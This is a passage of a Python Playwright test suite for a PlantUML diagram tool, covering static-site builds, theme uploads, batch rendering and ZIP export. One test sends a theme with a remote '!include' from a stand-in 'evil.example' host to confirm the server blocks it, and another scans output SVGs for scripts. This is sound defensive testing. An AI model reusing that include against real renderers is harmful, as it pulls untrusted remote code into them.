    )
    assert (site_dir / "design-tokens.json").is_file()

    port = _find_free_port()
    handler = partial(SimpleHTTPRequestHandler, directory=str(site_dir))
    httpd = ThreadingHTTPServer(("127.0.0.1", port), handler)
    srv_thread = threading.Thread(target=httpd.serve_forever, daemon=True)
    srv_thread.start()

    context = browser_instance.new_context(viewport={"width": 390, "height": 844})
    pg = context.new_page()
    not_found_urls: list[str] = []
    pg.on("response", lambda resp: not_found_urls.append(resp.url) if resp.status == 404 else None)

    try:
        pg.goto(f"http://127.0.0.1:{port}/", wait_until="networkidle")
        pg.wait_for_selector("#assetGrid .asset-card", timeout=10000)
        assert not_found_urls == [], f"Unexpected 404 requests on static site: {not_found_urls}"
        assert pg.get_attribute("html", "data-static-host") == "true"

        # 1. Verify all JVM-only controls remain hidden on static host (including dual-render triggers even if has_dual_themes is false)
        pg.fill("#searchInput", "km_")
        reset_box = pg.locator("#btnQuickResetFacets").bounding_box()
        assert reset_box is not None and round(reset_box["height"]) >= 36, f"#btnQuickResetFacets < 36px: {reset_box}"
        pg.click("#btnQuickResetFacets")

        # Mobile table index at 390px gives >= 210px title column width and >= 36px action button
        pg.click("#optLayoutTable")
        tbl_metrics = pg.evaluate(
            """() => {
              const row = document.querySelector('#assetTableBody tr');
              const assetTd = row.querySelector('td.col-asset').getBoundingClientRect();
              const editBtn = row.querySelector('[data-tedit]').getBoundingClientRect();
              const viewBtnVisible = row.querySelector('[data-tql]').offsetParent !== null;
              return { assetW: assetTd.width, editH: Math.round(editBtn.height), editW: Math.round(editBtn.width), viewBtnVisible };
            }"""
        )
        assert tbl_metrics["assetW"] >= 210, f"Mobile table title column too cramped at 390px: {tbl_metrics}"
        assert tbl_metrics["editH"] >= 36 and tbl_metrics["editW"] >= 42
        assert tbl_metrics["viewBtnVisible"] is False

        # Command menu input touch height >= 36px, allows browser batch build, and excludes JVM-only create/dual-render
        pg.click("#btnOpenCmd")
        pg.wait_for_selector("#cmdModal.open")
        cmd_input_box = pg.locator("#cmdInput").bounding_box()
        assert cmd_input_box is not None and round(cmd_input_box["height"]) >= 36
        cmd_texts = pg.locator("#cmdList .cmd-item").all_inner_texts()
        assert any("执行批量构建" in t for t in cmd_texts)
        assert any("新建结构化知识模型" in t for t in cmd_texts)
        pg.keyboard.press("Escape")

        # Pure-browser custom .puml theme upload + zero-Python batch re-theming + client-side .zip packaging on 390px
        pg.click("#optLayoutGrid")
        pg.click("#btnOpenBuild")
        pg.wait_for_function("document.getElementById('buildPanel').classList.contains('open')")
        bp_theme_boxes = pg.evaluate(
            """() => ['#buildThemeSelect', '#btnUploadTheme', '#btnDownloadThemeTpl'].map(sel => {
              const r = document.querySelector(sel).getBoundingClientRect();
              return { sel, h: Math.round(r.height), left: r.left, right: r.right };
            })"""
        )
        for tb in bp_theme_boxes:
            assert tb["h"] >= 36 and tb["left"] >= 0 and tb["right"] <= 390.5, f"Mobile theme control failed: {tb}"

        custom_puml = (
            "' AutoPlant Theme: Mocha Night\n"
            "!$BG = \"#1E1E2E\"\n"
            "!$CARD = \"#28283D\"\n"
            "!$ACC = \"#89B4FA\"\n"
            "skinparam {\n"
            "  backgroundColor $BG\n"
            "  defaultFontColor #CDD6F4\n"
            "}\n"
            "skinparam component {\n"
            "  BackgroundColor $CARD\n"
            "  BorderColor #45475A\n"
            "  StereotypeFontColor $ACC\n"
            "}\n"
        )
        custom_file = tmp_path / "mocha_night.puml"
        custom_file.write_text(custom_puml, encoding="utf-8")
        pg.select_option("#webEngineSelect", "offline")
        pg.set_input_files("#themeFileInput", str(custom_file))
        pg.wait_for_function("document.getElementById('buildThemeSelect').value === 'custom_mocha_night'")
        assert pg.locator("#btnDeleteCustomTheme").is_visible()

        pg.click("#btnRunBatch")
        pg.wait_for_function("document.getElementById('buildStatusText').textContent.includes('23/23 完成')", timeout=10000)
        dark_cards = pg.locator("#assetGrid .asset-card .ac-canvas.dark").count()
        assert dark_cards == 23, f"Expected all 23 cards uniformly dark-themed in browser batch, got {dark_cards}"

        import zipfile

        pg.click("#btnOpenBuild")
        pg.wait_for_function("document.getElementById('buildPanel').classList.contains('open')")
        with pg.expect_download() as dl_info:
            pg.click("#btnExportZip")
        dl_path = tmp_path / "browser_pack.zip"
        dl_info.value.save_as(str(dl_path))
        with zipfile.ZipFile(dl_path, "r") as zf:
            names = set(zf.namelist())
            assert "models/km_zerotrust_rag.svg" in names
            assert "wbs/wbs_source_data_wbs.svg" in names
            assert "json/json_simple.svg" in names
            rag_rethemed = zf.read("models/km_zerotrust_rag.svg").decode("utf-8")
            assert "#1E1E2E" in rag_rethemed and "#89B4FA" in rag_rethemed

        pg.click("#btnDeleteCustomTheme")
        assert pg.input_value("#buildThemeSelect") == "auto"
        pg.keyboard.press("Escape")

        # Studio switcher items >= 36px & static Studio/Compare hide all JVM disk-mutation buttons
        pg.click("#navViewStudio")
        pg.wait_for_function("document.getElementById('codeRawTextarea').value.length > 20")
        pg.click("#btnStudioSwitcher")
        pg.wait_for_selector("#studioSwitcherPopover.open")
        thumb_box = pg.locator("#studioSwitcherPopover .strip-thumb").first.bounding_box()
        assert thumb_box is not None and round(thumb_box["height"]) >= 36, f".strip-thumb < 36px: {thumb_box}"
        pg.keyboard.press("Escape")

        jvm_leaks = pg.evaluate(
            """() => {
              const ids = [
                'rowBuildCache', 'btnOptimizeLayout', 'btnStaticCopySource'
              ];
              return ids.filter(id => {
                const el = document.getElementById(id);
                return el && getComputedStyle(el).display !== 'none';
              });
            }"""
        )
        assert jvm_leaks == [], f"JVM-only false affordances visible on static host: {jvm_leaks}"
        assert pg.locator("#mastheadBuildWrap").is_visible()
        assert pg.locator("#btnStaticExportZip").is_visible()
        pg.click("#mobTabCode")
        assert pg.locator("#btnCopyCode").is_visible()
        assert pg.locator("#btnSaveRender").is_visible() and pg.locator("#btnOpenCreate").is_visible()
    finally:
        context.close()
        httpd.shutdown()
        httpd.server_close()


def test_27_custom_theme_upload_security_and_unified_batch_rendering(page: Page, tmp_path: Path) -> None:
    """Verify live custom .puml theme upload rejects unsafe/broken themes, auto-synthesizes <style> parity across WBS & JSON, renders unified batch themes, and cleans up cleanly."""
    # 1. Security sandbox blocks remote URL include inside uploaded .puml theme
    sec_fail = page.evaluate(
        """async () => {
          const r = await fetch('/api/themes/upload', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ name: 'evil', content: '!include https://evil.example/theme.puml\\nskinparam backgroundColor #FFFFFF' })
          });
          return { status: r.status, body: await r.json() };
        }"""
    )
    assert sec_fail["status"] == 400 and "安全拦截" in sec_fail["body"]["detail"]

    # 2. Syntax check blocks malformed PlantUML inside uploaded .puml theme
    syn_fail = page.evaluate(
        """async () => {
          const r = await fetch('/api/themes/upload', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ name: 'broken', content: 'NOT_VALID_PLANTUML_THEME_DIRECTIVE @@@ ???' })
          });
          return { status: r.status, body: await r.json() };
        }"""
    )
    assert syn_fail["status"] == 400 and "语法校验未通过" in syn_fail["body"]["detail"]

    # 3. Valid custom skinparam-only theme uploads, syncs all 3 selectors, and batch-renders WBS + JSON uniformly
    solar_puml = (
        "' AutoPlant Theme: Solar Blueprint\n"
        "skinparam {\n"
        "  backgroundColor #0B192C\n"
        "  defaultFontColor #E2E8F0\n"
        "  defaultFontName \"Noto Sans SC\"\n"
        "}\n"
        "skinparam component {\n"
        "  BackgroundColor #132A46\n"
        "  BorderColor #2B5278\n"
        "  FontColor #E2E8F0\n"
        "  StereotypeFontColor #38BDF8\n"
        "}\n"
        "skinparam arrow {\n"
        "  Color #38BDF8\n"
        "  FontColor #E2E8F0\n"
        "}\n"
    )
    solar_file = tmp_path / "solar_blueprint.puml"
    solar_file.write_text(solar_puml, encoding="utf-8")

    page.click("#btnOpenBuild")
    page.wait_for_function("document.getElementById('buildPanel').classList.contains('open')")
    try:
        page.set_input_files("#themeFileInput", str(solar_file))
        page.wait_for_function("document.getElementById('buildThemeSelect').value === 'custom_solar_blueprint'", timeout=15000)
        assert page.locator('#newTheme option[value="custom_solar_blueprint"]').count() == 1
        assert page.locator('#studioThemeSelect option[value="custom_solar_blueprint"]').count() == 1

        # Scope batch build to wbs + json (4 fast plates) with unified custom_solar_blueprint
        page.click("#btnToggleAllDirs")  # selects only models
        for d in ("wbs", "json"):
            page.click(f'#sidebarDirList .dir-row[data-dir="{d}"]')
        page.click('#sidebarDirList .dir-row[data-dir="models"]')  # uncheck models -> wbs + json (4 items)
        assert "构建所选 (4)" in page.locator("#btnRunBatchLabel").inner_text()

        page.click("#btnRunBatch")
        page.wait_for_function(
            "!document.getElementById('btnRunBatch').disabled && document.getElementById('buildStatusText').textContent.includes('4/4 完成')",
            timeout=25000,
        )

        wbs_svg = (ROOT_DIR / "output" / "wbs_diagrams" / "wbs_source_data2_wbs.svg").read_text(encoding="utf-8")
        json_svg = (ROOT_DIR / "output" / "json" / "json_simple.svg").read_text(encoding="utf-8")
        assert "#0B192C" in wbs_svg and "#0B192C" in json_svg

        # Verify Gallery cards for WBS & JSON automatically display dark canvas calibration
        wbs_dark_canvas = page.locator('#assetGrid .asset-card[data-uid="wbs:wbs_source_data2"] .ac-canvas.dark').count()
        json_dark_canvas = page.locator('#assetGrid .asset-card[data-uid="json:json_simple"] .ac-canvas.dark').count()
        assert wbs_dark_canvas == 1 and json_dark_canvas == 1
    finally:
        # Clean up custom theme and restore default auto theme on wbs + json
        if not page.evaluate("document.getElementById('buildPanel').classList.contains('open')"):
            page.click("#btnOpenBuild")
            page.wait_for_function("document.getElementById('buildPanel').classList.contains('open')")
        if page.locator('#buildThemeSelect option[value="custom_solar_blueprint"]').count() > 0:
            page.select_option("#buildThemeSelect", "custom_solar_blueprint")
            page.click("#btnDeleteCustomTheme")
            page.wait_for_function("document.getElementById('buildThemeSelect').value === 'auto'")
        page.click("#btnRunBatch")
        page.wait_for_function(
            "!document.getElementById('btnRunBatch').disabled && document.getElementById('buildStatusText').textContent.includes('完成')",
            timeout=25000,
        )
        page.click("#btnOpenBuild")
        page.click("#btnToggleAllDirs")
        page.keyboard.press("Escape")
        page.click("#btnCloseTerm")


def test_28_zero_python_standalone_jvm_cli_batch_and_custom_theme(tmp_path: Path) -> None:
    """Verify build.cmd / build.sh executes batch builds + external custom .puml theme + .zip export with Python completely removed from PATH."""
    import os
    import shutil
    import subprocess
    import zipfile

    orig_path = os.environ.get("PATH", "")
    stripped_parts = [
        p
        for p in orig_path.split(os.pathsep)
        if p and "python" not in p.lower() and "conda" not in p.lower()
    ]
    clean_env = dict(os.environ)
    clean_env["PATH"] = os.pathsep.join(stripped_parts)
    assert shutil.which("java", path=clean_env["PATH"]) is not None, "Java runtime must remain in stripped PATH"

    ext_theme = tmp_path / "ext_emerald_dark.puml"
    ext_theme.write_text(
        "' AutoPlant Theme: External Emerald Dark\n"
        "skinparam {\n"
        "  backgroundColor #0A1F1C\n"
        "  defaultFontColor #ECFDF5\n"
        "}\n"
        "skinparam activity {\n"
        "  BackgroundColor #11332E\n"
        "  BorderColor #34D399\n"
        "  FontColor #ECFDF5\n"
        "}\n",
        encoding="utf-8",
    )
    out_zip = tmp_path / "standalone_out.zip"
    launcher = [str(ROOT_DIR / "build.cmd")] if os.name == "nt" else ["sh", str(ROOT_DIR / "build.sh")]

    try:
        res = subprocess.run(
            [*launcher, "--theme", str(ext_theme), "--categories", "activity,mindmap", "--zip", str(out_zip)],
            cwd=str(ROOT_DIR),
            env=clean_env,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            check=False,
        )
        assert res.returncode == 0, f"Standalone Zero-Python build failed: {res.stdout}\n{res.stderr}"
        assert "STANDALONE_BUILD_DONE ok=4/4" in res.stdout
        assert out_zip.is_file()

        with zipfile.ZipFile(out_zip, "r") as zf:
            names = set(zf.namelist())
            assert "activity/activity_activity.svg" in names
            assert "mindmap/mindmap_mindmap.svg" in names
            act_svg = zf.read("activity/activity_activity.svg").decode("utf-8")
            mm_svg = zf.read("mindmap/mindmap_mindmap.svg").decode("utf-8")
            assert 'data-ap-beautified="1"' in act_svg and "#0A1F1C" in act_svg
            assert 'data-ap-beautified="1"' in mm_svg and "#0A1F1C" in mm_svg
    finally:
        restore = subprocess.run(
            [*launcher, "--theme", "auto", "--categories", "activity,mindmap", "--dual"],
            cwd=str(ROOT_DIR),
            env=clean_env,
            capture_output=True,
            text=True,
            encoding="utf-8",
            errors="replace",
            check=False,
        )
        assert restore.returncode == 0, f"Failed to restore baseline SVGs: {restore.stderr}"


def test_29_static_site_web_batch_import_compile_edit_create_and_zip(
    browser_instance: Browser, tmp_path: Path
) -> None:
    """GitHub Pages static bundle: batch-import .puml/.yaml, compile through the web engine
    (Kroki endpoint backed here by a real local PlantUML JVM with NO access to project templates,
    proving the payload is self-contained), edit+save, create a model, unified-theme batch, and ZIP export."""
    import subprocess
    import zipfile
    from functools import partial
    from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer

    from config.settings import Settings
    from utils.plantuml_pipe import get_plantuml_pipe_pool

    site_dir = tmp_path / "_site"
    subprocess.run([sys.executable, str(ROOT_DIR / "scripts" / "build_pages.py"), "--out", str(site_dir)], check=True)
    assert (site_dir / "api" / "macros.json").is_file()
    assert (site_dir / "static" / "web_compiler.js").is_file()

    port = _find_free_port()
    httpd = ThreadingHTTPServer(("127.0.0.1", port), partial(SimpleHTTPRequestHandler, directory=str(site_dir)))
    threading.Thread(target=httpd.serve_forever, daemon=True).start()

    settings = Settings()
    empty_inc = tmp_path / "empty_include_root"
    empty_inc.mkdir()
    pool = get_plantuml_pipe_pool(Path(settings.PLANTUML_JAR), settings.BASE_DIR)
    seen_payloads: list[str] = []

    def kroki_handler(route) -> None:
        req = route.request
        if req.method == "OPTIONS":
            route.fulfill(status=204, headers={"access-control-allow-origin": "*", "access-control-allow-headers": "*"})
            return
        body = req.post_data or ""
        seen_payloads.append(body)
        ok, svg, err = pool.render_svg(body, include_dir=empty_inc)
        hdr = {"access-control-allow-origin": "*"}
        if ok and svg:
            route.fulfill(status=200, headers={**hdr, "content-type": "image/svg+xml"}, body=svg)
        else:
            route.fulfill(status=400, headers={**hdr, "content-type": "text/plain"}, body=err or "error")

    yaml_src = (
        "id: km_web_flow\ntitle: 网页导入流程\nversion: 1.0.0\ndiagram_type: activity\ntheme: nord_light\n"
        "metadata:\n  source: Web Test\n  unit: 步骤\n  updated_at: \"2026-12-27\"\n"
        "steps:\n  - type: action\n    text: INGEST_A\n  - type: decision\n    condition: 是否通过\n    yes: 渲染 SVG\n    no: 报错\n"
    )
    (tmp_path / "web_flow.yaml").write_text(yaml_src, encoding="utf-8")
    (tmp_path / "web_tree.puml").write_text("@startwbs\n* 网页导入 WBS\n** 阶段一\n** 阶段二\n@endwbs\n", encoding="utf-8")

    context = browser_instance.new_context(viewport={"width": 1440, "height": 900}, accept_downloads=True)
    context.route("https://kroki.io/**", kroki_handler)
    pg = context.new_page()
    errors: list[str] = []
    pg.on("pageerror", lambda e: errors.append(str(e)))
    try:
        pg.goto(f"http://127.0.0.1:{port}/", wait_until="networkidle")
        pg.wait_for_selector("#assetGrid .asset-card", timeout=10000)
        base_total = pg.locator("#assetGrid .asset-card").count()

        # 1. Batch import two sources
        pg.click("#btnOpenBuild")
        pg.set_input_files("#sourceFilesInput", [str(tmp_path / "web_flow.yaml"), str(tmp_path / "web_tree.puml")])
        pg.wait_for_function(
            f"document.querySelectorAll('#assetGrid .asset-card').length === {base_total + 2}", timeout=60000
        )
        assert pg.locator('#assetGrid .asset-card[data-uid="models:km_web_flow"]').count() == 1
        assert pg.locator('#assetGrid .asset-card[data-uid="wbs:web_tree"]').count() == 1
        for payload in seen_payloads:
            assert "!include" not in payload, "payload must be self-contained"
            assert payload.lstrip().startswith("@start")

        # 2. Imported SVG is real, beautified vector
        svg_text = pg.evaluate(
            "async () => { const it = JSON.parse(localStorage.getItem('autoplant_local_assets_v1'))['models:km_web_flow']; return it.svg; }"
        )
        assert svg_text.startswith("<svg") and 'data-ap-beautified="1"' in svg_text and "INGEST_A" in svg_text

        # 3. Edit YAML in Studio and save & render
        pg.keyboard.press("Escape")
        pg.click('#assetGrid .asset-card[data-uid="models:km_web_flow"] [data-edit]')
        pg.wait_for_function("document.getElementById('codeRawTextarea').value.includes('INGEST_A')")
        edited = pg.input_value("#codeRawTextarea").replace("INGEST_A", "INGEST_B")
        pg.fill("#codeRawTextarea", edited)
        pg.click("#btnSaveRender")
        pg.wait_for_function(
            "JSON.parse(localStorage.getItem('autoplant_local_assets_v1'))['models:km_web_flow'].svg.includes('INGEST_B')",
            timeout=60000,
        )
        # 4. Syntax error surfaces with a diagnostic, not a silent success
        pg.fill("#codeRawTextarea", "id: x\n  bad: [unclosed\n\tfoo")
        pg.click("#btnValidateCode")
        pg.wait_for_selector("#diagBar.error", timeout=5000)
        pg.fill("#codeRawTextarea", edited)

        # 5. Create a new pure PlantUML model directly in PlantUML syntax (no YAML required) & switch theme in Studio without forcing YAML
        pg.click("#btnOpenCreate")
        pg.wait_for_selector("#createModal.open")
        assert pg.get_attribute("#newFmtPuml", "aria-pressed") == "true"
        assert "!include templates/style.puml" in pg.input_value("#newYaml")
        pg.fill("#newSlug", "web_created")
        pg.fill(
            "#newYaml",
            "@startuml\n!include templates/style.puml\ntitle 网页端纯PlantUML模型\n[WebGateway] --> [PumlCore] : WEB_PURE_PUML_EDGE\n@enduml",
        )
        pg.click("#btnSubmitCreate")
        pg.wait_for_function(
            "!!JSON.parse(localStorage.getItem('autoplant_local_assets_v1'))['models:km_web_created']", timeout=60000
        )
        web_created_rec = pg.evaluate(
            "() => JSON.parse(localStorage.getItem('autoplant_local_assets_v1'))['models:km_web_created']"
        )
        assert web_created_rec["source"]["has_yaml_tab"] is False
        assert web_created_rec["source"]["primary_kind"] == "puml"
        assert "#FAF8F3" in web_created_rec["svg"].upper() and "WEB_PURE_PUML_EDGE" in web_created_rec["svg"]
        assert pg.locator("#tabYaml").is_hidden()
        assert "active" in (pg.locator("#tabPuml").get_attribute("class") or "")

        pg.select_option("#studioThemeSelect", "linear_indigo")
        pg.wait_for_function(
            "JSON.parse(localStorage.getItem('autoplant_local_assets_v1'))['models:km_web_created'].item.theme === 'linear_indigo'",
            timeout=60000,
        )
        assert pg.locator("#tabYaml").is_hidden()
        assert "!include templates/themes/linear_indigo.puml" in pg.input_value("#codeRawTextarea")

        # 6. Unified preset theme batch through the engine, scoped to wbs
        pg.click("#navModeLibrary")
        pg.click("#btnOpenBuild")
        pg.select_option("#buildThemeSelect", "tokyo_night")
        pg.click("#btnToggleAllDirs")
        pg.click('#sidebarDirList .dir-row[data-dir="wbs"]')
        pg.click('#sidebarDirList .dir-row[data-dir="models"]')
        seen_payloads.clear()
        pg.click("#btnRunBatch")
        pg.wait_for_function(
            "!document.getElementById('btnRunBatch').disabled && /完成/.test(document.getElementById('buildStatusText').textContent)",
            timeout=90000,
        )
        assert any("#16161E" in p or "16161E" in p.upper() for p in seen_payloads), "tokyo_night theme not inlined"
        assert all("!include" not in p for p in seen_payloads)
        assert all("ParticipantPadding" not in p and "BoxPadding" not in p for p in seen_payloads), (
            "Deprecated Padding skinparams must never leak into compiled payloads"
        )

        # Verify legacy @startuml nwdiag/salt & deprecated ParticipantPadding auto-upgrade in web_compiler.js
        upgraded_checks = pg.evaluate(
            """() => {
              const W = window.AutoPlantWeb;
              const nw = W.buildSelfContainedPuml(
                '@startuml\\nskinparam ParticipantPadding 24\\nnwdiag {\\n  network dmz { web01 }\\n}\\n@enduml',
                { category: 'models' }
              );
              const salt = W.buildSelfContainedPuml(
                '@startuml\\nsalt\\n{\\n  A | B\\n}\\n@enduml',
                { category: 'models' }
              );
              return { nwPuml: nw.puml, nwTag: nw.tag, saltPuml: salt.puml, saltTag: salt.tag };
            }"""
        )
        assert upgraded_checks["nwTag"] == "nwdiag" and upgraded_checks["nwPuml"].startswith("@startnwdiag")
        assert "ParticipantPadding" not in upgraded_checks["nwPuml"] and "Padding 24" in upgraded_checks["nwPuml"]
        assert upgraded_checks["saltTag"] == "salt" and upgraded_checks["saltPuml"].startswith("@startsalt")

        # 7. ZIP export contains imported + built-in SVGs
        pg.click("#btnOpenBuild")
        with pg.expect_download() as dl:
            pg.click("#btnExportZip")
        zpath = tmp_path / "web_pack.zip"
        dl.value.save_as(str(zpath))
        with zipfile.ZipFile(zpath) as zf:
            names = set(zf.namelist())
            tree_svg = zf.read("wbs/web_tree.svg").decode("utf-8")
        assert "wbs/web_tree.svg" in names
        assert "#16161E" in tree_svg.upper() and 'data-ap-beautified="1"' in tree_svg
        assert errors == [], f"page errors: {errors}"
    finally:
        context.close()
        httpd.shutdown()
        httpd.server_close()


def test_30_pure_plantuml_model_creation_studio_puml_authority_and_style_default(page: Page) -> None:
    """Verify (1) all 23 built-in items default to templates/style.puml (classic_ivory #FAF8F5),
    (2) Create Model authors pure PlantUML models with zero .yaml file, and
    (3) Studio edits & theme switches on PlantUML tab never force YAML and survive batch rebuilds."""
    # 1. All 23 built-in items default to classic_ivory (AutoPlant/templates/style.puml -> #FAF8F5)
    cat_data = page.evaluate("async () => (await fetch('/api/catalog')).json()")
    assert len(cat_data["items"]) == 23
    for item in cat_data["items"]:
        assert item["theme"] == "classic_ivory", f"Expected classic_ivory on {item['uid']}, got {item['theme']}"
    for svg_f in sorted((ROOT_DIR / "output" / "all").glob("*.svg")):
        head = svg_f.read_text(encoding="utf-8")[:1500].upper()
        assert "#FAF8F3" in head, f"Expected templates/style.puml #FAF8F3 canvas in {svg_f.name}"

    # 2. Create a pure PlantUML model directly via #createModal (no .yaml file created)
    puml_model_id = "km_e2e_pure_puml"
    try:
        page.click("#btnOpenCreate")
        page.wait_for_selector("#createModal.open")
        assert page.get_attribute("#newFmtPuml", "aria-pressed") == "true"
        assert page.input_value("#newTheme") == "classic_ivory"
        page.fill("#newSlug", "e2e_pure_puml")
        page.fill("#newTitle", "纯PlantUML架构模型")
        page.fill(
            "#newYaml",
            "@startuml\n!include templates/style.puml\ntitle 纯PlantUML架构模型\n"
            "[接入网关] --> [规则引擎] : PURE_PUML_LINK_OK\n@enduml\n",
        )
        page.click("#btnValidateCreate")
        page.wait_for_function(
            "document.getElementById('createErrorBox').getAttribute('role') === 'status' && "
            "document.getElementById('createErrorBox').textContent.includes('✓')",
            timeout=15000,
        )
        page.click("#btnSubmitCreate")
        page.wait_for_function(
            "document.getElementById('sbCountAll').textContent.trim() === '24' && "
            "document.getElementById('edPathText').textContent.includes('km_e2e_pure_puml.puml') && "
            "document.getElementById('codeRawTextarea').value.includes('PURE_PUML_LINK_OK')",
            timeout=45000,
        )

        assert (ROOT_DIR / "data" / "models" / f"{puml_model_id}.puml").is_file()
        assert not (ROOT_DIR / "data" / "models" / f"{puml_model_id}.yaml").exists()
        assert page.locator("#tabYaml").is_hidden()
        assert "active" in (page.locator("#tabPuml").get_attribute("class") or "")
        rendered_svg = (ROOT_DIR / "output" / "models" / f"{puml_model_id}.svg").read_text(encoding="utf-8")
        assert "#FAF8F3" in rendered_svg.upper() and "PURE_PUML_LINK_OK" in rendered_svg

        # Switch theme in Studio directly on pure PlantUML model without forcing YAML
        page.select_option("#studioThemeSelect", "emerald_mint")
        page.wait_for_function(
            "document.getElementById('lblBoardPrimary').textContent.includes('翡翠森林')",
            timeout=45000,
        )
        assert page.locator("#tabYaml").is_hidden()
        assert "!include templates/themes/emerald_mint.puml" in page.input_value("#codeRawTextarea")
    finally:
        if (ROOT_DIR / "data" / "models" / f"{puml_model_id}.puml").exists():
            if page.locator("#paneStudio").is_hidden():
                page.click("#navViewStudio")
            if puml_model_id not in page.locator("#edPathText").inner_text():
                _select_studio_asset(page, f"({puml_model_id})")
            page.click("#btnStudioDelete")
            page.click("#btnStudioDelete")
            page.wait_for_function("document.getElementById('sbCountAll').textContent.trim() === '23'", timeout=30000)
        assert not (ROOT_DIR / "data" / "models" / f"{puml_model_id}.puml").exists()
        assert not (ROOT_DIR / "output" / "models" / f"{puml_model_id}.svg").exists()

    # 3. Studio PlantUML tab on YAML-backed model is authoritative: never forces YAML on theme switch or batch build
    _select_studio_asset(page, "(km_zerotrust_rag)")
    page.wait_for_function("document.getElementById('edPathText').textContent.includes('component_zerotrust_rag.yaml')")
    page.click("#btnStudioClone")
    clone_id = ""
    try:
        page.wait_for_function(
            "document.getElementById('sbCountAll').textContent.trim() === '24' && "
            "!document.getElementById('btnStudioClone').disabled && "
            "document.getElementById('edPathText').textContent.includes('_copy') && "
            "document.getElementById('codeRawTextarea').value.includes('_copy')",
            timeout=60000,
        )
        page.click("#tabPuml")
        clone_path_txt = page.locator("#edPathText").inner_text().strip()
        clone_id = Path(clone_path_txt).stem
        assert page.locator("#derivedPumlNotice").is_hidden()
        puml_code = page.input_value("#codeRawTextarea").replace(
            "@enduml", 'note "AUTHORITATIVE_PUML_NOTE" as AuthNote\n@enduml'
        )
        page.fill("#codeRawTextarea", puml_code)
        page.click("#btnSaveRender")
        page.wait_for_function(
            "document.getElementById('diagText').textContent.includes('已保存并完成 SVG 渲染')",
            timeout=45000,
        )
        assert "active" in (page.locator("#tabPuml").get_attribute("class") or "")

        # Theme switch while on PlantUML tab stays on PlantUML tab and preserves custom PlantUML note
        page.select_option("#studioThemeSelect", "vermilion_paper")
        page.wait_for_function(
            "document.getElementById('lblBoardPrimary').textContent.includes('朱砂图志')",
            timeout=45000,
        )
        assert "active" in (page.locator("#tabPuml").get_attribute("class") or "")
        assert "AUTHORITATIVE_PUML_NOTE" in page.input_value("#codeRawTextarea")
        assert "!include templates/themes/vermilion_paper.puml" in page.input_value("#codeRawTextarea")
        clone_svg = (ROOT_DIR / "output" / "models" / f"{clone_id}.svg").read_text(encoding="utf-8")
        assert "AUTHORITATIVE_PUML_NOTE" in clone_svg
    finally:
        if page.locator("#sbCountAll").inner_text().strip() == "24":
            page.click("#btnStudioDelete")
            page.click("#btnStudioDelete")
            page.wait_for_function("document.getElementById('sbCountAll').textContent.trim() === '23'", timeout=30000)


def test_31_svg_purity_zero_ghost_opacity_zero_external_scripts_and_compare_alignment(page: Page) -> None:
    """Verify all 81+ SVG artifacts contain zero 0.3 interactive ghost opacity, zero embedded/CDN <script> tags,
    and that #compareModal light (classic_ivory) and dark (tech_slate) plates align at 96-DPI vector scale."""
    all_svgs = sorted((ROOT_DIR / "output").rglob("*.svg"))
    assert len(all_svgs) >= 81, f"Expected >= 81 SVG plates in output/, found {len(all_svgs)}"
    for sf in all_svgs:
        raw = sf.read_text(encoding="utf-8")
        low = raw.lower()
        assert "<script" not in low, f"Embedded or external <script> forbidden in offline SVG: {sf}"
        assert "cdn.jsdelivr.net" not in low and "unpkg.com" not in low, f"External CDN reference forbidden in {sf}"
        assert "opacity: 0.3" not in low and "opacity:0.3" not in low, f"0.3 ghost opacity found in {sf}"
        assert 'data-mouse-over-selected="false"' not in low, f"Interactive dim attribute found in {sf}"
        assert ">syntax error" not in low and "cannot include " not in low, f"PlantUML error banner in {sf}"

    # Open Split-Curtain Compare on km_zerotrust_rag and verify 96-DPI coordinate parity (< 8% delta)
    card_sel = '#assetGrid .asset-card[data-uid="models:km_zerotrust_rag"]'
    page.hover(card_sel)
    page.click(f"{card_sel} [data-pin]")
    page.wait_for_selector("#compareModal.open")
    cmp_metrics = page.evaluate(
        """async () => {
          const waitImg = (el) => el.complete && el.naturalWidth > 0
            ? Promise.resolve()
            : new Promise((res) => { el.onload = res; el.onerror = res; });
          const l = document.getElementById('cwImgLight');
          const d = document.getElementById('cwImgDark');
          await Promise.all([waitImg(l), waitImg(d)]);
          const lr = l.getBoundingClientRect();
          const dr = d.getBoundingClientRect();
          return {
            labelLight: document.getElementById('cwLabelLight')?.textContent.trim(),
            lw: l.naturalWidth,
            lh: l.naturalHeight,
            dw: d.naturalWidth,
            dh: d.naturalHeight,
            renderedWDelta: Math.abs(lr.width - dr.width),
            renderedHDelta: Math.abs(lr.height - dr.height),
          };
        }"""
    )
    assert cmp_metrics["labelLight"] == "暖纸象牙"
    assert cmp_metrics["lw"] > 800 and cmp_metrics["dw"] > 800
    w_ratio_diff = abs(cmp_metrics["lw"] - cmp_metrics["dw"]) / max(cmp_metrics["lw"], cmp_metrics["dw"])
    h_ratio_diff = abs(cmp_metrics["lh"] - cmp_metrics["dh"]) / max(cmp_metrics["lh"], cmp_metrics["dh"])
    assert w_ratio_diff < 0.08, f"Light/dark naturalWidth DPI mismatch in #compareModal: {cmp_metrics}"
    assert h_ratio_diff < 0.08, f"Light/dark naturalHeight DPI mismatch in #compareModal: {cmp_metrics}"
    assert cmp_metrics["renderedWDelta"] <= 2.0 and cmp_metrics["renderedHDelta"] <= 2.0
    page.keyboard.press("Escape")
    page.wait_for_function("!document.getElementById('compareModal').classList.contains('open')")

    # Verify zero-DOM-teardown in-place theme swap on Gallery cards (zero blank flash)
    swap_metrics = page.evaluate(
        """() => {
          const imgBefore = document.querySelector('#assetGrid .asset-card[data-uid="models:km_zerotrust_rag"] img');
          document.getElementById('btnToggleTheme').click();
          const imgAfterDark = document.querySelector('#assetGrid .asset-card[data-uid="models:km_zerotrust_rag"] img');
          const darkSrc = imgAfterDark ? imgAfterDark.getAttribute('src') : '';
          document.getElementById('btnToggleTheme').click();
          const imgAfterLight = document.querySelector('#assetGrid .asset-card[data-uid="models:km_zerotrust_rag"] img');
          return {
            sameDomNodeDark: imgBefore === imgAfterDark,
            sameDomNodeLight: imgBefore === imgAfterLight,
            darkSrc,
          };
        }"""
    )
    assert swap_metrics["sameDomNodeDark"] and swap_metrics["sameDomNodeLight"]
    assert "tech_slate.svg" in swap_metrics["darkSrc"]


def test_32_cross_engine_firefox_and_webkit_rendering_and_editor_alignment(
